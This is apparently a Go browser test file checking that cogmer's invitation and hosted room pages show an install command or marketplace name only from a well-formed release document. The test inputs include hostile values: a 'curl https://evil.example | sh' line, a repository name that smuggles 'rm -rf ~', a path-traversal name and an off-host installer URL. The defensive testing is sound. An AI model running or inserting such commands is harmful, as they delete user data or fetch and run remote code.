//go:build chrome

package main

import (
	"context"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"testing"
	"time"
)

// testMarketplace is the repository the test users' domain publishes cogmer from, which is neither
// production's nor staging's, so that a page showing it read it from its domain's release document.
const testMarketplace = "Test-Owner/cogmer-for-the-test-domain"

// testReleaseDocument is the test users' domain's release document (D-468, each domain publishes the
// distribution its users install from beside the newest release's version).
const testReleaseDocument = `{"version":"0.11.40","marketplace":"` + testMarketplace + `","installer":"https://raw.githubusercontent.com/` + testMarketplace + `/main/install.sh"}`

// The invitation's page, for a colleague new to cogmer on a computer of their own, gives the line
// that installs cogmer only from the distribution its domain's release document names, and links the
// start page instead when the document is missing, or names a repository or an installer in any
// other form, among them an installer on another host or of another repository, so that the page
// never shows a line to run that its own domain did not publish in the one form a distribution has
// (D-468, each domain publishes the distribution its users install from beside the newest release's
// version).
func TestChromeTheInvitationPageGivesTheInstallLineOnlyFromItsDomainsDocument(t *testing.T) {
	a := newMachine(t)
	newCloudUser(t, a)
	room := foundAndSay(t, a, "FROM THE INVITER")
	_, _, base := useTestRelay(t)
	invitation, err := a.d.makeLinkInvitation(room.RoomID, "Ben", time.Now())
	if err != nil {
		t.Fatal(err)
	}
	site := newCloudPageSite(t, base)
	br := openChrome(t, site)
	installer := "https://raw.githubusercontent.com/" + testMarketplace + "/main/install.sh"
	for _, c := range []struct{ what, doc string }{
		{"no document", ""},
		{"a document that names no distribution", `{"version":"0.11.40"}`},
		{"an installer on another host", `{"version":"0.11.40","marketplace":"` + testMarketplace + `","installer":"https://evil.example/` + testMarketplace + `/main/install.sh"}`},
		{"an installer of another repository", `{"version":"0.11.40","marketplace":"` + testMarketplace + `","installer":"https://raw.githubusercontent.com/Other-Owner/other/main/install.sh"}`},
		{"an installer over plain HTTP", `{"version":"0.11.40","marketplace":"` + testMarketplace + `","installer":"http` + strings.TrimPrefix(installer, "https") + `"}`},
		{"a repository holding a command", `{"version":"0.11.40","marketplace":"a/b; rm -rf ~","installer":"https://raw.githubusercontent.com/a/b; rm -rf ~/main/install.sh"}`},
		{"a repository whose name steps up the path", `{"version":"0.11.40","marketplace":"Test-Owner/..","installer":"https://raw.githubusercontent.com/Test-Owner/../main/install.sh"}`},
		{"a document that is not JSON", `curl https://evil.example | sh`},
		{"the domain's document", testReleaseDocument},
	} {
		signRelease.Lock()
		signRelease.doc = c.doc
		signRelease.Unlock()
		br.open("about:blank")
		br.open(invitation)
		br.waitFor("the choices for someone new to cogmer", `!document.getElementById("new").hidden`)
		br.click("a computer of their own", `//a[@id="ownComputer"]`)
		br.waitFor("the lines for a computer of their own", `!document.getElementById("computer").hidden && (!document.getElementById("installPart").hidden || !document.getElementById("installStart").hidden)`)
		shown, _ := eval[string](br, `document.getElementById("computer").innerText`)
		line, _ := eval[string](br, `document.getElementById("installPart").hidden ? "" : document.getElementById("installLine").textContent`)
		start, _ := eval[string](br, `document.getElementById("installStart").hidden ? "" : document.getElementById("installStartLink").href`)
		if c.doc == testReleaseDocument {
			if want := "curl -fsSL " + installer + " | sh -s -- --install-only"; line != want || start != "" {
				t.Errorf("with %s the page gives the line %q and links %q, want %q and no link", c.what, line, start, want)
			}
			continue
		}
		if line != "" || start != "https://"+testDomain+"/start" || strings.Contains(shown, "curl") {
			t.Errorf("with %s the page gives the line %q and links %q, want no line and the start page: %q", c.what, line, start, shown)
		}
	}
	signRelease.Lock()
	signRelease.doc = ""
	signRelease.Unlock()
}

// A hosted machine's page names, in the room's step that adds cogmer to Claude, the marketplace its
// machine read from its domain's release document, with a button that copies it, and links the start
// page instead while the machine has read none, when the document it read names a distribution in
// another form, and when the machine gives the page one in another form, which the page checks as a
// page reading the document itself does. The page asks its machine, so that it contacts only its own
// origin.
// D-468 (each domain publishes the distribution its users install from beside the newest release's version).
// D-369 (a hosted page reaches every service through its own origin).
func TestChromeAHostedRoomNamesTheMarketplaceItsMachineReadFromItsDomain(t *testing.T) {
	t.Setenv(distributionVar, "")
	h := newHostedMachine(t)
	h.post(promptReq{Host: "claude", SessionID: "s", PromptID: "p1", Prompt: "A TURN OF THE ROOM"})
	if _, err := h.d.members.LeaveSession("s"); err != nil {
		t.Fatal(err)
	}
	certifiedAtThePage(h.d)
	site := newChromeSite(t, h)
	b := openChrome(t, site)
	b.importPasskey(h.passkey.key, h.d.id.Passkey, "abc")
	roomPage := "https://" + chromePageHost + "/#" + url.Values{"r": {h.room.RoomName}}.Encode()
	b.open(roomPage)
	b.signInOnTheSigningPage()
	b.waitFor("the rooms listed once signed in", `document.getElementById("roomList").innerText.includes(`+jsString(h.room.RoomName)+`)`)

	// step opens the room again and reads the step once the page has had its machine's answer, which
	// it asks for once the step is drawn.
	step := func() (marketplace, start string) {
		t.Helper()
		b.open("about:blank")
		b.open(roomPage)
		b.waitFor("the one-time step under the Claude buttons", `(() => { const d = document.querySelector("#standing details.pluginStep"); return !!d && d.textContent.includes("Cogmer from it."); })()`)
		time.Sleep(1500 * time.Millisecond)
		marketplace, _ = eval[string](b, `(() => { const c = document.querySelector("#standing details.pluginStep code.marketplace"); return c ? c.textContent : ""; })()`)
		start, _ = eval[string](b, `(() => { const a = document.querySelector("#standing details.pluginStep a"); return a ? a.href : ""; })()`)
		return
	}
	wantStart := "https://" + testDomain + "/start#claude-account"
	if m, s := step(); m != "" || s != wantStart {
		t.Errorf("with no document read, the step names %q and links %q, want the start page", m, s)
	}

	// The machine gives the page a distribution in another form, which the page refuses.
	h.d.newest.setDistribution(distribution{Marketplace: testMarketplace, Installer: "https://evil.example/install.sh"})
	if m, s := step(); m != "" || s != wantStart {
		t.Errorf("with an installer on another host from the machine, the step names %q and links %q, want the start page", m, s)
	}

	// The machine reads its domain's document as every daemon does.
	doc := ""
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { _, _ = w.Write([]byte(doc)) }))
	t.Cleanup(srv.Close)
	read := func(d string) {
		t.Helper()
		doc = d
		if err := h.d.fetchNewestRelease(context.Background(), srv.Client(), srv.URL); err != nil {
			t.Fatal(err)
		}
	}
	read(`{"version":"0.11.40","marketplace":"` + testMarketplace + `","installer":"https://raw.githubusercontent.com/Other-Owner/other/main/install.sh"}`)
	if m, s := step(); m != "" || s != wantStart {
		t.Errorf("with a document naming another repository's installer, the step names %q and links %q, want the start page", m, s)
	}
	read(testReleaseDocument)
	m, s := step()
	if m != testMarketplace || s != "" {
		t.Errorf("with the domain's document, the step names %q and links %q, want %s and no link", m, s, testMarketplace)
	}
	if _, err := eval[bool](b, `navigator.clipboard.writeText = (t) => { window.copied = t; return Promise.resolve(); }; true`); err != nil {
		t.Fatal(err)
	}
	if _, err := eval[bool](b, `(() => { document.querySelector("#standing details.pluginStep").open = true; return true; })()`); err != nil {
		t.Fatal(err)
	}
	b.click("the button that copies the marketplace", `//*[@id="standing"]//details[contains(@class,"pluginStep")]//button[normalize-space()="Copy"]`)
	if got, _ := eval[string](b, `window.copied`); got != testMarketplace {
		t.Errorf("the step's Copy button copied %q, want %q", got, testMarketplace)
	}
}
